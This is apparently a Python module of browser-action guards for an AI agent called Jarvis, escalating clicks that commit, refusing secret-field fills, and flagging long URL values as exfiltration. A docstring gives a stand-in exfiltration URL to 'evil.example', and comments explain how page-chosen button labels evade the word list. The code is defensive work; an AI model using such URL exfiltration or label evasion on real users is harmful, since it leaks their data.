"""When a browser action needs the user, beyond what its tool name says.

## The problem this solves

Tiers are per tool, and the browser's tools are each two different acts.
`browser.click` is "click the third search result" and it is "click Place
order". `browser.fill` is "type *cheap flights to Delhi* into the search
box" and it is "type a card number". One tier cannot be right for both: at
confirm, Jarvis cannot search the web without a tap per click, which is the
same as not being able to search the web. At auto, it clicks anything.

So the tier stays `auto` and these predicates raise it back to `confirm`
for the subset that actually commits something. A rule names one by
`escalate = "..."`, and because escalation only ever *raises* a tier it
keeps the property the whole policy layer rests on: adding a rule can
tighten but never loosen (see tiers.py).

## Why this is less frightening than it sounds

The agent's browser carries no profile and no cookies (browser.py). It is
signed out of every site, with no saved address and no saved card. It
therefore cannot spend the user's money by clicking, because there is no
stored means of payment to spend — buying would require typing a card
number, which `wants_a_secret` refuses outright rather than escalating.

What remains is real but bounded: committing to something on a public form
(a signup, a booking enquiry, a contact form), and leaking data outward
through a URL. Those are what these predicates look for.

## Why a denylist of words, which is not a security boundary

`commits_something` matches button text. Button text is attacker-chosen:
a page can label its purchase button "continue" and slip past. That is
worth being honest about — this is a usability guard that keeps Jarvis
from blundering into an obvious commitment, not a boundary that holds
against a page built to defeat it. The boundary is the empty cookie jar.

The two predicates that *are* boundaries are `wants_a_secret`, which
refuses rather than asks, and `url_carries_payload`, which is a length
test rather than a word list and so cannot be worded around.
"""

from __future__ import annotations

import re
from typing import Callable
from urllib.parse import urlsplit, parse_qsl

# A search term is short. An exfiltrated document is not. Everything a
# person types into a search box fits in this; `?notes=<4kb of file>` does
# not. Picked above the longest realistic query rather than at the shortest
# interesting payload, because the cost of being wrong differs: a false
# confirm is one tap, a false auto is silent egress.
MAX_QUERY_VALUE = 160

# Text on a control that takes an action the user would mind being taken
# without them. Word-boundary matched, case-insensitively.
COMMITTING = (
    r"buy|purchase|order|checkout|check out|pay|payment|subscribe|"
    r"book now|reserve|confirm|place order|complete|send|submit|"
    r"delete|remove|cancel|unsubscribe|sign up|signup|register|"
    r"apply now|donate|bid|accept|agree"
)
_COMMITTING = re.compile(rf"\b({COMMITTING})\b", re.IGNORECASE)

# Field names and labels that want something Jarvis must never type.
SECRET_FIELD = (
    r"password|passwd|pwd|passcode|pin\b|otp|one[- ]time|2fa|mfa|"
    r"card number|cardnumber|credit card|debit card|ccnum|cc-number|"
    r"cvv|cvc|security code|expiry|expiration|"
    r"ssn|social security|national insurance|passport|tax id|"
    r"routing|account number|iban|sort code|bank"
)
_SECRET_FIELD = re.compile(SECRET_FIELD, re.IGNORECASE)

# A bare card-like run of digits, whatever the field claims to be.
_CARD_LIKE = re.compile(r"(?:\d[ -]?){13,19}")


def url_carries_payload(args: dict) -> str:
    """Escalate `browser.open` when the URL is carrying data outward.

    A URL is an outbound channel; `https://evil.example/?notes=<secrets>`
    is exfiltration wearing a link. The original policy answered this by
    confirming every navigation, which also meant confirming every search.

    This asks the narrower question — is anything *riding* on this URL —
    so an ordinary search goes through untouched and a long opaque value
    does not. Credentials in the authority are always worth a look, and a
    non-http scheme is refused by the tool itself.
    """
    url = str(args.get("url") or "").strip()
    if not url:
        return ""
    try:
        parts = urlsplit(url)
    except ValueError:
        return "the URL could not be parsed"

    if "@" in (parts.netloc or ""):
        return "the address has credentials in it"

    for key, value in parse_qsl(parts.query, keep_blank_values=True):
        if len(value) > MAX_QUERY_VALUE:
            return (f"`{key}` carries {len(value)} characters out to "
                    f"{parts.hostname or 'that host'}")
    if len(parts.fragment) > MAX_QUERY_VALUE:
        return f"the URL fragment carries {len(parts.fragment)} characters"
    return ""


def commits_something(args: dict) -> str:
    """Escalate a click or key press that looks like it commits.

    Reads `expect`, which the tool already requires the caller to supply
    and already re-checks against the live page before acting, so this is
    judging the same string the page will be held to rather than a label
    the model invented.
    """
    for key in ("expect", "selector", "ref"):
        text = str(args.get(key) or "")
        hit = _COMMITTING.search(text)
        if hit:
            return f"“{hit.group(0)}” commits something"

    # A blind click names nothing, so nothing can be judged. Ask.
    if args.get("blind") and not str(args.get("expect") or "").strip():
        return "a blind click, with nothing named to check against"

    # Enter is deliberately *not* escalated, though it does submit forms.
    # Enter is how a search box is used, so confirming it costs the whole
    # feature — "look this up for me" becomes a tap per lookup. What it
    # buys is small: to reach a form whose submission costs anything, the
    # turn would already have had to type a card number or a password,
    # and `wants_a_secret` refuses those outright. The commitment case is
    # taken instead at the button, by the branch above.
    return ""


def wants_a_secret(args: dict) -> str:
    """Escalate a fill that is being pointed at a credential or a card.

    This one is a real boundary, not a nudge: entering passwords, card
    numbers and government identifiers is something Jarvis does not do at
    any tier, so the tool refuses on this reason rather than asking. It is
    kept here, beside the others, so there is one place that answers "what
    about this browser action is dangerous".
    """
    for key in ("expect", "selector", "ref"):
        text = str(args.get(key) or "")
        hit = _SECRET_FIELD.search(text)
        if hit:
            return f"“{hit.group(0)}” is a credential or payment field"

    text = str(args.get("text") or "")
    if _CARD_LIKE.fullmatch(text.strip()):
        return "the text looks like a card or account number"
    return ""


PREDICATES: dict[str, Callable[[dict], str]] = {
    "url_carries_payload": url_carries_payload,
    "commits_something": commits_something,
    "wants_a_secret": wants_a_secret,
}
